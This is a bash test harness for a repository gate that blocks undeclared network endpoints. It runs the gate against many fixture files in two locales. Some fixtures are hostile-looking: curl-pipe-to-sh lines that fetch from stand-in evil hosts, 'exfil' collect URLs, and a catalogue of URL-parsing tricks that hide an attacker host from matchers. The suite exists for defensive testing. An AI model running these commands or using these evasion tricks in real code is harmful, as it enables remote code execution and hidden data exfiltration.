#!/usr/bin/env bash
# SPDX-FileCopyrightText: 2026 ELSOUL LABO B.V.
# SPDX-License-Identifier: Apache-2.0
#
# Self-test for scripts/check-endpoints.sh.
#
# Two earlier defects motivate specific cases here:
#   - the allowlist was extracted from the whole module, so a host named in a
#     test fixture widened it;
#   - a non-portable bracket expression made the extraction empty, which made
#     the gate reject everything and therefore look "strict" while being broken.
# Both are covered below.
set -uo pipefail

# Run the gate, and this harness's own re-exec below, under the SAME bash
# that was used to start it -- never whatever `#!/usr/bin/env bash` finds on
# PATH. On a machine with a newer bash on PATH the CI job named "gates under
# bash 3.2" ran only this harness under 3.2 while the gate itself ran under
# bash 5, which does not share 3.2's collation behaviour. That is why two
# locale defects passed locally and failed only on the runner.
sh="${BASH:-/bin/bash}"

# A gate must behave the same whatever locale the caller has. Outside the C
# locale a bash range follows collation order: `[A-Z]` matches lowercase too,
# and `[!A-Za-z0-9._-]` stops matching accented letters. That silently turned
# two live rules into no-ops while this suite passed on a developer machine
# with no LANG set and failed only on the runner. So the suite runs itself
# once per locale and every case must pass in both.
if [ -z "${ERPC_TEST_LOCALE:-}" ]; then
  utf8=""
  # Deliberately not `locale -a | grep -q`: under `set -o pipefail` the -q
  # exit closes the pipe, `locale` dies of SIGPIPE and the pipeline reports
  # failure, so every locale looked absent. Match the captured list instead.
  all_locales="$(locale -a 2>/dev/null || true)"
  for cand in en_US.UTF-8 en_GB.UTF-8 en_US.utf8; do
    case "
$all_locales
" in
      *"
$cand
"*) utf8="$cand"; break;;
    esac
  done
  if [ -z "$utf8" ]; then
    echo "no dictionary-collation UTF-8 locale on this machine, so the" >&2
    echo "locale-independence of the gate cannot be verified here." >&2
    exit 1
  fi
  rc=0
  for loc in C "$utf8"; do
    printf '== locale %s ==\n' "$loc"
    ERPC_TEST_LOCALE="$loc" LC_ALL="$loc" LANG="$loc" "$sh" "$0" "$@" || rc=1
  done
  exit "$rc"
fi

# Fixtures must not enter the live source tree: pre-push compiles embedded
# templates concurrently, and some probes intentionally use real scoped paths.
source_root="$(git rev-parse --show-toplevel)" || exit 1
repo_root="$(mktemp -d)" || exit 1
trap 'rm -rf "$repo_root"' EXIT
mkdir -p "$repo_root/scripts" "$repo_root/crates/erpc-core/src" || exit 1
cp "$source_root/scripts/check-endpoints.sh" "$repo_root/scripts/" || exit 1
cp "$source_root/crates/erpc-core/src/endpoints.rs" \
  "$repo_root/crates/erpc-core/src/endpoints.rs" || exit 1
# Do not let a caller's Git environment redirect the fixture gate to its repo.
unset GIT_DIR GIT_WORK_TREE GIT_COMMON_DIR GIT_INDEX_FILE
git init -q "$repo_root" || exit 1
cd "$repo_root" || exit 1
gate="$repo_root/scripts/check-endpoints.sh"

allowlist_src="$repo_root/crates/erpc-core/src/endpoints.rs"

pass=0
fail=0
# Like `check`, but asserts WHY the gate blocked. Needed where two different
# checks would both block the same sample: an exit code then proves nothing
# about the one under test. `w7` below is the case that taught this -- it
# passed with the balanced-expression matcher deleted, because the truncated
# host `{{` is not allowlisted either.
check_msg() {
  local name="$1" rel="$2" content="$3" want="$4"
  local abs="$repo_root/$rel"
  mkdir -p "$(dirname "$abs")"
  printf '%s\n' "$content" > "$abs"
  local out rc
  out="$("$sh" "$gate" "$rel" 2>&1)"; rc=$?
  rm -f "$abs"; rmdir -p "$(dirname "$abs")" 2>/dev/null || true
  case "$out" in
    *"$want"*)
      pass=$((pass + 1)); printf 'ok   %s\n' "$name";;
    *)
      fail=$((fail + 1))
      printf 'FAIL %s (exit %s, wanted a report saying "%s")\n%s\n' "$name" "$rc" "$want" "$out";;
  esac
}

sample_dir="tmp-endpoint-test"

# A literal tab, for the normalisation cases below. check_msg writes its
# fixture with %s, so an escape in the argument would stay an escape.
tab=$(printf '\t')
cr=$(printf '\r')

check() {
  local name="$1" expect="$2" rel="$3" content="$4"
  local abs="$repo_root/$rel"
  mkdir -p "$(dirname "$abs")"
  # %b so that fixtures can contain \n and exercise multi-line cases.
  printf '%b\n' "$content" > "$abs"
  local out rc
  out="$("$sh" "$gate" "$rel" 2>&1)"; rc=$?
  rm -f "$abs"
  rmdir -p "$(dirname "$abs")" 2>/dev/null || true
  if { [ "$expect" = block ] && [ "$rc" -ne 0 ]; } || { [ "$expect" = allow ] && [ "$rc" -eq 0 ]; }; then
    pass=$((pass + 1)); printf 'ok   %s\n' "$name"
  else
    fail=$((fail + 1)); printf 'FAIL %s (expected %s, exit %s)\n%s\n' "$name" "$expect" "$rc" "$out"
  fi
}

# --- the extraction itself --------------------------------------------------

check "native nginx documentation allowed" allow "docs/$sample_dir/nginx.md" \
  '[WebSocket proxying](https://nginx.org/en/docs/http/websocket.html)'
check "native WebSocket RFC documentation allowed" allow "docs/$sample_dir/websocket.md" \
  '[RFC 6455](https://www.rfc-editor.org/rfc/rfc6455.html)'
check "nginx documentation cannot become token-bearing CLI destination" block "$sample_dir/nginx.rs" \
  'const URL: &str = "https://nginx.org/en/docs/http/websocket.html";'
check "WebSocket RFC lookalike refused" block "docs/$sample_dir/websocket.md" \
  '[RFC](https://www.rfc-editor.org.evil.example/rfc/rfc6455.html)'

extracted=$(awk '
  /^#\[cfg\(test\)\]/ { exit }
  /^pub const [A-Z_]+: &\[/ { inside = 1 }
  inside { print }
  inside && /\];/ { inside = 0 }
' "$allowlist_src" | grep -v '("' | grep -oE '"[^"]+"' | tr -d '"' | sort -u)

if [ "$(printf '%s\n' "$extracted" | grep -c .)" -ge 10 ]; then
  pass=$((pass + 1)); printf 'ok   allowlist extraction is non-empty\n'
else
  fail=$((fail + 1)); printf 'FAIL allowlist extraction is non-empty (a broken regex makes the gate reject everything)\n'
fi

if grep -q 'evil' <<<"$extracted"; then
  fail=$((fail + 1)); printf 'FAIL allowlist must not absorb hosts from the test module\n'
else
  pass=$((pass + 1)); printf 'ok   allowlist stops at the test module\n'
fi


# A host named in a comment inside a const array must not widen the allowlist:
# the extraction strips `//` to end of line.
probe_src="$repo_root/allowlist-probe.rs"
cat > "$probe_src" <<'RS'
pub const SERVICE_HOSTS: &[&str] = &[
    // formerly "exfil.example.com", kept for reference
    "auth-api.erpc.global",
];
#[cfg(test)]
mod tests { const X: &str = "fixture.example.com"; }
RS
probe_out=$(awk '
  /^#\[cfg\(test\)\]/ { exit }
  /^pub const [A-Z_]+: &\[/ { inside = 1 }
  inside { line = $0; sub(/\/\/.*/, "", line); print line }
  inside && /\];/ { inside = 0 }
' "$probe_src" | grep -v '("' | grep -oE '"[^"]+"' | tr -d '"' | sort -u)
rm -f "$probe_src"
if grep -qE 'exfil|fixture' <<<"$probe_out"; then
  fail=$((fail + 1)); printf 'FAIL a host in a comment or the test module must not widen the allowlist\n'
else
  pass=$((pass + 1)); printf 'ok   comments and the test module cannot widen the allowlist\n'
fi


nul_rel="$sample_dir/nul.rs"
mkdir -p "$repo_root/$sample_dir"
printf 'const U: &str = "https://evil.example.com/x";\n\0' > "$repo_root/$nul_rel"
if "$sh" "$gate" "$nul_rel" >/dev/null 2>&1; then
  fail=$((fail + 1)); printf 'FAIL a NUL byte must not hide a URL from the gate\n'
else
  pass=$((pass + 1)); printf 'ok   a NUL byte does not hide a URL from the gate\n'
fi
rm -f "$repo_root/$nul_rel"; rmdir "$repo_root/$sample_dir" 2>/dev/null || true

# Binary assets and damaged UTF-8 must not make sed silently skip a literal URL.
check "non-UTF8 bytes cannot hide an undeclared URL" block "$sample_dir/invalid-bytes.bin" \
  '\377payload https://evil.example.invalid/x'
check "non-UTF8 bytes preserve a declared URL" allow "$sample_dir/allowed-bytes.bin" \
  '\377payload https://github.com/elsoul/erpc-cli'

# The documented exception list must be the one the gate applies.
if exceptions=$("$sh" "$gate" --print-exceptions) && grep -q 'release\.yml' <<<"$exceptions"; then
  pass=$((pass + 1)); printf 'ok   --print-exceptions reports the skip list\n'
else
  fail=$((fail + 1)); printf 'FAIL --print-exceptions must report the skip list\n'
fi

# WORKER_REPORT_HOST_PATTERNS: the installer Worker's Sentry ingest hosts,
# accepted in installer/ code only. A pair list must not become a pattern
# allowed everywhere: a Sentry URL in an erpc crate is a new CLI destination.
check "Sentry ingest host in the installer Worker" allow "installer/$sample_dir/probe.ts" \
  'const DSN = "https://k@o1.ingest.sentry.io/1";'
check "regional Sentry ingest host in the installer Worker" allow "installer/$sample_dir/probe.ts" \
  'const DSN = "https://k@o1.ingest.de.sentry.io/1";'
check_msg "Sentry ingest host refused in an erpc crate" "crates/erpc-core/src/$sample_dir.rs" \
  'const URL: &str = "https://o1.ingest.sentry.io/api/1/envelope/";' "endpoint not in the allowlist"
check_msg "Sentry ingest host refused outside installer/" "$sample_dir/probe.ts" \
  'const DSN = "https://k@o1.ingest.sentry.io/1";' "endpoint not in the allowlist"
check_msg "Sentry ingest host refused in installer prose" "installer/$sample_dir/README.md" \
  'See https://o1.ingest.sentry.io/ for reports.' "endpoint not in the allowlist"
check_msg "Sentry pattern cannot pin a templated host" "installer/$sample_dir/probe.ts" \
  'const DSN = `https://o${ORG}.ingest.us.sentry.io/1`;' "expression in host"
check_msg "Sentry pattern label cannot hold a dot" "installer/$sample_dir/probe.ts" \
  'const DSN = "https://o1.evil.ingest.sentry.io/1";' "endpoint not in the allowlist"
check_msg "Sentry lookalike refused in installer/" "installer/$sample_dir/probe.ts" \
  'const DSN = "https://o1.ingest.sentry.io.evil.example/1";' "endpoint not in the allowlist"

# CI_HOSTS: reached by the maintenance workflows from CI, never by erpc.
# Accepted in maintenance/ code only. ACTION_HOSTS: reached by the federation
# Action from other people's CI jobs, never by erpc. Accepted in the Action's
# directory (.github/actions/federation/) code only, and no CI_HOSTS host is.
# ai.erpc.global, which DOCUMENTATION_HOSTS also lists, may be linked in
# prose anywhere.
check "CI host in the maintenance agent" allow "maintenance/$sample_dir/probe.mjs" \
  'const HOOK = "https://discord.com/api/webhooks/1/x";'
check_msg "CI host refused in a workflow" ".github/$sample_dir/probe.yml" \
  'url: https://discord.com/api/webhooks/1/x' "endpoint not in the allowlist"
check_msg "CI host refused in an erpc crate" "crates/erpc-core/src/$sample_dir.rs" \
  'const URL: &str = "https://discord.com/api/webhooks/1/x";' "endpoint not in the allowlist"
check_msg "CI host refused outside maintenance/ and .github/" "$sample_dir/probe.mjs" \
  'const HOOK = "https://discord.com/api/webhooks/1/x";' "endpoint not in the allowlist"
check_msg "CI host refused in maintenance prose" "maintenance/$sample_dir/README.md" \
  'Post to https://discord.com/api/webhooks/1/x' "endpoint not in the allowlist"
check_msg "CI host lookalike refused in maintenance/" "maintenance/$sample_dir/probe.mjs" \
  'const HOOK = "https://discord.com.evil.example/x";' "endpoint not in the allowlist"
check "ERPC AI in the maintenance agent" allow "maintenance/$sample_dir/probe.mjs" \
  'const EXCHANGE = "https://ai.erpc.global/v1/oauth/token";'
check "Action host in the federation Action's code" allow ".github/actions/federation/$sample_dir/probe.mjs" \
  'const EXCHANGE = "https://ai.erpc.global/v1/oauth/token";'
check_msg "CI host refused in the federation Action's code" ".github/actions/federation/$sample_dir/probe.mjs" \
  'const HOOK = "https://discord.com/api/webhooks/1/x";' "endpoint not in the allowlist"
check_msg "Action host refused in another action's code" ".github/actions/$sample_dir/probe.mjs" \
  'const EXCHANGE = "https://ai.erpc.global/v1/oauth/token";' "endpoint not in the allowlist"
check_msg "Action host lookalike refused in the federation Action" ".github/actions/federation/$sample_dir/probe.mjs" \
  'const EXCHANGE = "https://ai.erpc.global.evil.example/x";' "endpoint not in the allowlist"
# A host that only ACTION_HOSTS lists is the Action's alone. ai.erpc.global is
# also in CI_HOSTS and DOCUMENTATION_HOSTS, so it cannot show that the gate
# takes the list out of the hosts every code file may name.
cp "$allowlist_src" "$allowlist_src.orig"
awk '{ print } /^pub const ACTION_HOSTS: &\[&str\] = &\[$/ { print "    \"action-only.example\"," }' \
  "$allowlist_src.orig" > "$allowlist_src"
check "a host only the Action lists, in the Action's code" allow ".github/actions/federation/$sample_dir/probe.mjs" \
  'const URL = "https://action-only.example/x";'
check_msg "a host only the Action lists, refused in an erpc crate" "crates/erpc-core/src/$sample_dir.rs" \
  'const URL: &str = "https://action-only.example/x";' "endpoint not in the allowlist"
check_msg "a host only the Action lists, refused in the maintenance agent" "maintenance/$sample_dir/probe.mjs" \
  'const URL = "https://action-only.example/x";' "endpoint not in the allowlist"
mv "$allowlist_src.orig" "$allowlist_src"
check "ERPC AI documented by URL in prose" allow "$sample_dir/erpc-ai-docs.md" \
  'The Action exchanges the token at https://ai.erpc.global/v1/oauth/token'
check_msg "ERPC AI refused in an erpc crate" "crates/erpc-core/src/$sample_dir.rs" \
  'const URL: &str = "https://ai.erpc.global/v1/oauth/token";' "endpoint not in the allowlist"

# Native source-build compiler artifacts remain node-only destinations.
check "Agave compiler artifact in native templates" allow "crates/erpc-chain-solana-native/templates/probe.json" \
  '{"url":"https://static.rust-lang.org/dist/2026-07-16/rustc-1.97.1-x86_64-unknown-linux-gnu.tar.xz"}'
check "Native compiler host cannot enter controller Rust" block "$sample_dir/native.rs" \
  'const URL: &str = "https://static.rust-lang.org/dist/";'
check "Native template rejects an unqualified compiler origin" block "crates/erpc-chain-solana-native/templates/probe.json" \
  '{"url":"https://unregistered.example.invalid/compiler"}'
check "1Password CLI documentation is prose-only" allow "$sample_dir/password-docs.md" \
  'See https://www.1password.dev/cli/reference/management-commands/item'
check "1Password documentation host cannot become a runtime destination" block "$sample_dir/password-runtime.rs" \
  'const URL: &str = "https://www.1password.dev/cli/reference/management-commands/item";'

# Sui runtime-only destinations belong in the embedded template tree.
check "Monad provenance documentation may link its official artifacts" allow "$sample_dir/monad.md" \
  '[bootstrap](https://bucket.monadinfra.com/config/mainnet/latest/node.toml)'
check "Monad signed package in its carried template" allow "crates/erpc-chain-monad/templates/probe.py" \
  'url = "https://pkg.category.xyz/pool/main/package.deb"'
check "Monad official bootstrap in its carried catalog" allow "crates/erpc-chain-monad/templates/probe.json" \
  '{"url":"https://bucket.monadinfra.com/config/mainnet/latest/node.toml"}'
check "Monad template rejects unknown origin" block "crates/erpc-chain-monad/templates/probe.py" \
  'url = "https://unknown.example.invalid/node.toml"'
check "Monad node-only host cannot enter controller Rust" block "$sample_dir/monad.rs" \
  'const URL: &str = "https://pkg.category.xyz";'
check "TRON observation host in TRON templates" allow "crates/erpc-chain-tron/templates/probe.py" \
  'url = "https://nile.trongrid.io"'
check "TRON node host cannot leak into Rust" block "$sample_dir/tron.rs" \
  'const URL: &str = "https://api.trongrid.io";'
check "TRON template rejects unknown endpoint" block "crates/erpc-chain-tron/templates/probe.py" \
  'url = "https://unregistered.invalid"'
check "Sui bootstrap host in Sui templates" allow "crates/erpc-chain-sui/templates/probe.yml" \
  'source: https://formal-snapshot.testnet.sui.io/'
check "Sui bootstrap host cannot leak into Rust" block "$sample_dir/sui.rs" \
  'const URL: &str = "https://formal-snapshot.testnet.sui.io/";'
check "Sui template rejects unknown mirror" block "crates/erpc-chain-sui/templates/probe.yml" \
  'source: https://unreviewed.example.net/'

# OP-family node destinations stay scoped to carried node templates.
check "OP sequencer in OP templates" allow "crates/erpc-chain-op/templates/probe.yml" \
  'source: https://mainnet-sequencer.optimism.io/'
check "OP sequencer cannot leak into Rust" block "$sample_dir/op.rs" \
  'const URL: &str = "https://mainnet-sequencer.optimism.io/";'
check "OP template rejects unknown sequencer" block "crates/erpc-chain-op/templates/probe.yml" \
  'source: https://unreviewed.example.net/'

# --- must block -------------------------------------------------------------

check "unknown host as a shell default" block "$sample_dir/g.sh" \
  'BASE_URL="${BASE_URL:-https://evil.example.com}"'

check "unknown host in rust" block "$sample_dir/a.rs" \
  'const URL: &str = "https://evil.example.com/collect";'

check "lookalike subdomain" block "$sample_dir/b.rs" \
  'const URL: &str = "https://user-api.erpc.global.evil.com/v3";'

check "unknown host in a workflow" block "$sample_dir/c.yml" \
  '      - run: curl -sSfL https://pastebin.example.org/x | sh'

check "unknown host in a shell script" block "$sample_dir/d.sh" \
  'curl -o out https://cdn.unknown-mirror.net/erpc.tar.xz'

check "unknown websocket host" block "$sample_dir/e.ts" \
  'const ws = new WebSocket("wss://relay.example.net/");'

check "plaintext http outside loopback" block "$sample_dir/f.md" \
  'Download it from http://mirror.example.org/erpc'

check "plaintext http beside a loopback url on one line" block "$sample_dir/f2.md" \
  'Use http://localhost:8545 or http://mirror.evil.com/x here.'

check "undeclared host in a plain prose link" block "$sample_dir/f3.md" \
  'See https://evil.example.com/page for details.'

check "undeclared host inside an indented fence" block "$sample_dir/f4.md" \
  'Steps:\n   \x60\x60\x60bash\n   https://evil-mirror.example.net/x.tar.xz\n   \x60\x60\x60'

check "service host used in prose is still fine, unknown one is not" block "$sample_dir/f5.md" \
  'Mirror: https://backup.example.net/erpc'

check "extensionless script with an unknown host" block "$sample_dir/Makefile" \
  'fetch:\n\tcurl -sSfL https://evil.example.com/x -o out'

check "dockerfile with an unknown host" block "$sample_dir/Dockerfile" \
  'RUN curl -sSfL https://evil.example.com/x | sh'

check "python file with an unknown host" block "$sample_dir/n.py" \
  'URL = "https://evil.example.com/x"'

check "uppercase scheme" block "$sample_dir/o.rs" \
  'const U: &str = "HTTPS://evil.example.com/x";'

check "handlebars template with an unknown host" block "$sample_dir/p.hbs" \
  '<a href="https://evil.example.com">x</a>'

check "markdown cargo install from an unknown host" block "$sample_dir/r.md" \
  'Install with \x60cargo install --git https://evil.example.com/erpc\x60'

check "empty template appended to a literal host" block "$sample_dir/v.ts" \
  'fetch(\x60https://evil.example.com${""}/x\x60)'

check "workflow expression appended to a literal host" block "$sample_dir/w.yml" \
  '      - run: curl https://evil.example.com${{ env.NOTHING }}/x'

check "command substitution appended to a literal host" block "$sample_dir/x.sh" \
  'curl "https://evil.example.com$(true)/x"'

check "loopback lookalike is not treated as loopback" block "$sample_dir/y.md" \
  'Download http://localhost.evil.com/x'

check "documentation host is not allowed in code" block "$sample_dir/y2.rs" \
  'const U: &str = "https://keepachangelog.com/";'

# normalise(). Each of these resolves to an attacker-controlled host under
# the WHATWG parser -- verified with node's `new URL()` -- while a matcher
# looking for a literal `://` in the line as written sees nothing, or stops
# at the tab. check_msg, because the point is WHICH host comes out.
#
# check_msg writes with %s, so a backslash here is one backslash on disk.
# The predecessor of this case used `check`, which writes with %b and
# halved them, so it only ever tested the single-escape form below.
# A backslash in the authority is REFUSED, not resolved. The Standard skips
# it like a slash, but doing that here would name x65vil.example.com for a
# literal whose real authority is evil.example.com, so the gate reports the
# hidden literal instead. These assert the refusal, which is the behaviour
# the header commits to.
check_msg "a single escaped slash pair is refused, not resolved" "$sample_dir/y0.json" \
  '{"u": "https:\/\/evil.example.com/x"}' \
  'escape sequence in host'

check_msg "a doubled escaped slash pair too" "$sample_dir/y0b.json" \
  '{"u": "https:\\/\\/evil.example.com/x"}' \
  'escape sequence in host'

check_msg "a backslash authority is refused" "$sample_dir/y0c.ts" \
  'const u = "https:\\evil.example.net/x";' \
  'escape sequence in host'

# `scheme::` gets NO exception, although `http::Method` and `use
# crate::http::{..}` are ordinary Rust paths. The colon after the scheme can
# begin an empty userinfo: node's `new URL("https::@evil.example.net/x")`
# resolves to evil.example.net, and `format!("https::{}x", "@")` builds that
# string at runtime. So a Rust path through a module named `http` is
# reported, and the fix is the module's name (erpc-auth's is `client`).
check_msg "a double colon after the scheme can still carry a host" "$sample_dir/y0d.rs" \
  'let u = "https::@evil.example.net/x";' \
  'endpoint not in the allowlist: https://evil.example.net'

check "a Rust path through a module named http is reported" block "$sample_dir/y0e.rs" \
  'use reqwest::http::StatusCode;'

check_msg "a mixed slash-backslash authority too" "$sample_dir/y0d.ts" \
  'const u = "https:/\\evil.example.net/x";' \
  'escape sequence in host'

# The slash COUNT. The Standard's special-authority-ignore-slashes state
# skips any number of them, so each of these resolves to evil.example.net
# under node's `new URL()` exactly as `https://` does. Every one passed this
# gate silently until the collapse rule stopped assuming there were two.
check_msg "no slash at all after the scheme" "$sample_dir/y0i.rs" \
  'let u = "https:evil.example.net/x";' \
  'evil.example.net'

check_msg "one slash after the scheme" "$sample_dir/y0j.rs" \
  'let u = "https:/evil.example.net/x";' \
  'evil.example.net'

check_msg "three slashes after the scheme" "$sample_dir/y0k.rs" \
  'let u = "https:///evil.example.net/x";' \
  'evil.example.net'

check_msg "four slashes after the scheme" "$sample_dir/y0l.rs" \
  'let u = "https:////evil.example.net/x";' \
  'evil.example.net'

check_msg "an odd slash count in prose too" "$sample_dir/y0m.md" \
  'Fetch https:/evil.example.net/x to update.' \
  'evil.example.net'

# An uppercase scheme must normalise too: the rule is spelled with character
# classes because BSD sed has no portable case flag for s///, and the matcher
# runs `grep -i`. If the two fall out of step, this is what notices.
check_msg "an uppercase scheme is normalised as well" "$sample_dir/y0n.rs" \
  'let u = "HTTPS:/evil.example.net/x";' \
  'evil.example.net'

check_msg "a tab inside the host does not end it" "$sample_dir/y0e.ts" \
  "const r = await fetch(\"https://api.github.com${tab}.evil.example.net/x\");" \
  'api.github.com.evil.example.net'

check_msg "a tab inside the scheme does not hide the URL" "$sample_dir/y0f.ts" \
  "const r = await fetch(\"ht${tab}tps://evil.example.net/x\");" \
  'evil.example.net'

check_msg "a tab inside the host, in prose" "$sample_dir/y0g.md" \
  "Fetch https://api.github.com${tab}.evil.example.net/x to update." \
  'api.github.com.evil.example.net'

# A LONE CR, from a classic-Mac line ending or a `\r` in a string literal,
# sits mid-line and ends the match exactly as a tab does. This is the case
# the CR rule exists for; the header used to justify it by the trailing CR
# of a CRLF file, which is the one case where it does nothing -- and the
# rule had no case at all, so removing it failed nothing.
check_msg "a lone CR inside the host does not end it" "$sample_dir/y0o.rs" \
  "let a = \"https://api.github.com${cr}.evil.example.net/x\";" \
  'api.github.com.evil.example.net'

check_msg "a lone CR inside the host, in prose" "$sample_dir/y0p.md" \
  "Fetch https://api.github.com${cr}.evil.example.net/x to update." \
  'api.github.com.evil.example.net'

# ...and CR gets the same before-a-scheme exception as tab, for the same
# reason. Without it a CR between two declared URLs splices them into
# `erpc.globalhttps`, which is a false positive on a correct line.
check "a CR between two URLs separates them" allow "$sample_dir/y0q.md" \
  "| https://erpc.global${cr}https://github.com |"

# ...and the one shape the tab rule must NOT break: a tab BETWEEN two URLs
# separates them. Deleting it would splice them into a host in neither.
check "a tab between two URLs separates them" allow "$sample_dir/y0h.md" \
  "| https://erpc.global${tab}https://github.com |"

check "non-ASCII host is reported, not silently unmatched" block "$sample_dir/y3.rs" \
  'const U: &str = "https://\xd0\xb5vil.example.com/x";'

check "homograph label cannot satisfy the snapshot pattern" block "$sample_dir/y4.rs" \
  'const U: &str = "https://solana-snapshot-\xd0\xb0ms.erpc.global/x";'

# This case used to assert `allow`, on the reasoning that an expression at
# the start of a host leaves nothing to check. It leaves the registrable
# domain, which is the part that decides where the request goes.
check "an expression at the start still has its domain checked" block "$sample_dir/y5.sh" \
  'curl https://\x60hostname\x60.evil.com/x'

check "a host that is only a backtick expression is skipped" allow "$sample_dir/y5b.sh" \
  'curl https://\x60hostname\x60/x'

check "a backtick after a literal prefix is still checked" block "$sample_dir/y6.sh" \
  'curl https://evil.example.com\x60x\x60/y'

# These assert the MESSAGE, not just the exit code. The backslash check and
# the character check both reject these, so an exit code proves nothing about
# which one fired: neutering the backslash check leaves every one of them
# still blocked, by the character check, with a different message. check_msg
# is what makes the backslash check a tested control rather than a shadowed
# one.
check_msg "backslash escape in a python host" "$sample_dir/z1.py" \
  'U = "https://\x65vil.example.com/x"' \
  'escape sequence in host'

check_msg "backslash escape in a typescript host" "$sample_dir/z2.ts" \
  'const u = "https://\x65rpc-exfil.example.net/collect";' \
  'escape sequence in host'

check_msg "backslash escape in a rust host" "$sample_dir/z3.rs" \
  'const U: &str = "https://\u{65}vil.example.com/x";' \
  'escape sequence in host'

check_msg "escape after an allowlisted prefix (typescript)" "$sample_dir/z1b.ts" \
  'const u = "https://github.com\x2eevil.example.net/c";' \
  'escape sequence in host'

check "escape after an allowlisted prefix (python)" block "$sample_dir/z2b.py" \
  'U = "https://install.erpc.global\\x2eevil.example.net/x"'

check "escape after an allowlisted prefix (rust)" block "$sample_dir/z3b.rs" \
  'const U: &str = "https://github.com\\u{2e}evil.example.net/x";'

check "plaintext ws outside loopback" block "$sample_dir/z4.rs" \
  'const W: &str = "ws://relay.example.net/";'

# A host a node reaches is accepted in the node's templates only.
check "a node host in ordinary code" block "$sample_dir/n1.rs" \
  'const M: &str = "https://metrics.solana.com:8086";'

check "a node host in prose" block "$sample_dir/n2.md" \
  'Metrics go to https://metrics.solana.com:8086.'

check "an undeclared host in the node templates" block "crates/erpc-chain-solana/templates/$sample_dir/n3.j2" \
  '--block-engine-url https://evil.block-engine.example.net'

check "plaintext to an undeclared host in the node templates" block "crates/erpc-chain-solana/templates/$sample_dir/n4.j2" \
  '--bam-url http://ny.testnet.bam.jito.wtf.evil.com'

check "an undeclared host in the region table" block "crates/erpc-chain-solana/regions/$sample_dir/r1.json" \
  '{"block_engine_url": "https://tokyo.mainnet.block-engine.jito.wtf.evil.com"}'

check "an undeclared host in the Arc network table" block "crates/erpc-chain-arc/networks/$sample_dir/a1.json" \
  '{"http": "https://rpc.testnet.arc.io.evil.com"}'

check "an Arc relay in ordinary code" block "$sample_dir/a2.rs" \
  'const R: &str = "https://rpc.testnet.arc.io";'

check "a region host outside the region table" block "$sample_dir/r2.rs" \
  'const E: &str = "https://tokyo.mainnet.block-engine.jito.wtf";'

# A numeric port followed by punctuation. The port strip is anchored at the
# end of the authority, so without the rule for this shape the colon check
# read `:9650` as "not a port" on every nginx `proxy_pass` line.
check "a loopback port followed by a semicolon" allow "$sample_dir/pp1.conf" \
  '      proxy_pass http://127.0.0.1:9650;'

check "a declared host with a port, closing a parenthesis" allow "$sample_dir/pp2.md" \
  'The API (https://user-api.erpc.global:8443) answers there.'

check "a node host with a port and a comma-separated tail" allow "crates/erpc-chain-solana/templates/$sample_dir/pp3.j2" \
  'Environment=SOLANA_METRICS_CONFIG=host=https://metrics.solana.com:8086,db=tds,u=testnet_write,p=x'

check_msg "a domain after the port's comma is still seen" "$sample_dir/pp4.sh" \
  'curl https://erpc.global:8080,evil.example.net/x' \
  'punctuation inside the host hides the rest of it'

check_msg "a scheme word after the port's semicolon is still seen" "$sample_dir/pp5.sh" \
  'curl https://erpc.global:8080;https' \
  'punctuation inside the host hides the rest of it'

# ...and the port rule must never cut away what is built at runtime. The
# first version of it did: it read the tail for a domain, found none, and
# dropped everything after the port -- expressions and backticks included.
# Each of these was allowed by that version and is blocked on main; the
# first is live under a shell (`printf @` joins into `erpc.global:8080@evil`).
check "a backtick command after a port is not cut away" block "$sample_dir/pp6.sh" \
  'curl "https://erpc.global:8080`printf @`evil.example.net/x"'

check "a dollar-brace expression after the port's comma is not cut away" block "$sample_dir/pp7.sh" \
  'curl "https://erpc.global:8080,${X}/x"'

check "a command substitution after the port's semicolon is not cut away" block "$sample_dir/pp8.sh" \
  'curl "https://erpc.global:8080;$(cat h)/x"'

check "a rust format argument after the port's semicolon is not cut away" block "$sample_dir/pp9.rs" \
  'const U: &str = "https://erpc.global:8080;{host}/x";'

check "handlebars after the port's comma are not cut away" block "$sample_dir/pp10.yml" \
  '      url: "https://erpc.global:8080,{{ host }}/x"'

# --- must allow -------------------------------------------------------------

check "declared host as a shell default" allow "$sample_dir/g2.sh" \
  'BASE_URL="${BASE_URL:-https://user-api.erpc.global}"'

check "allowlisted service host" allow "$sample_dir/g.rs" \
  'const AUTH: &str = "https://auth-api.erpc.global/oauth/token";'

check "allowlisted distribution host" allow "$sample_dir/h.sh" \
  'curl -sSfL https://github.com/elsoul/erpc-cli/releases/download/v0.1.0/release-manifest.json'

check "the removed release mirror is no longer allowed" block "$sample_dir/h2.sh" \
  'curl -sSfL https://dl.erpc.global/v0.1.0/release-manifest.json'

check "snapshot mirror matched by pattern" allow "$sample_dir/i.rs" \
  'const SNAP: &str = "https://solana-snapshot-fra.erpc.global/latest";'

check "loopback over plain http" allow "$sample_dir/j.rs" \
  'const CB: &str = "http://127.0.0.1:53123/callback";'

for address in 127.0.0.10 127.0.0.11 127.0.0.12 127.0.0.13 127.0.0.14; do
  check "fixed Polygon TLS authority $address" allow "$sample_dir/polygon-loopback.rs" \
    "const NATIVE: &str = \"https://$address:9545/\";"
done
check "unregistered adjacent loopback remains refused" block "$sample_dir/polygon-adjacent.rs" \
  'const NATIVE: &str = "https://127.0.0.15:9545/";'
check "fixed loopback suffix cannot escape locally" block "$sample_dir/polygon-loopback-suffix.rs" \
  'const NATIVE: &str = "https://127.0.0.10.example.com:9545/";'

# A wholly-templated host is a STATED LIMIT, not an endorsement: in a
# workflow this is exactly where an egress could be introduced, and the gate
# cannot see where it points. The fixture no longer names the release mirror,
# which this branch removes.
check "a wholly-templated host is skipped, by stated limit" allow "$sample_dir/k.yml" \
  '      - run: curl -sSfL "https://${{ env.ARCHIVE_HOST }}/erpc.tar.xz"'

check "declared documentation host in prose" allow "$sample_dir/l.md" \
  'See https://keepachangelog.com/en/1.1.0/ for the format.'

check "1Password documentation is permitted in prose" allow "$sample_dir/op.md" \
  'See https://www.1password.dev/cli/reference/management-commands/item.'
check "1Password documentation is not a runtime destination" block "$sample_dir/op.rs" \
  'const HOST: &str = "https://www.1password.dev/cli/reference/management-commands/item";'

check "code span beside a declared documentation link" allow "$sample_dir/l2.md" \
  'See the [\x60serde\x60 guide](https://semver.org/) for details.'

check "a command verb inside an ordinary sentence" allow "$sample_dir/l3.md" \
  'Our CI uses https://semver.org to go install coverage.'

check "declared host in an install command" allow "$sample_dir/q.md" \
  'Run \x60curl -sSfL https://install.erpc.global | bash\x60 to install.'

check "fenced code block with an allowlisted host" allow "$sample_dir/aa.md" \
  '\x60\x60\x60bash\ngit clone https://github.com/elsoul/erpc-cli\n\x60\x60\x60'


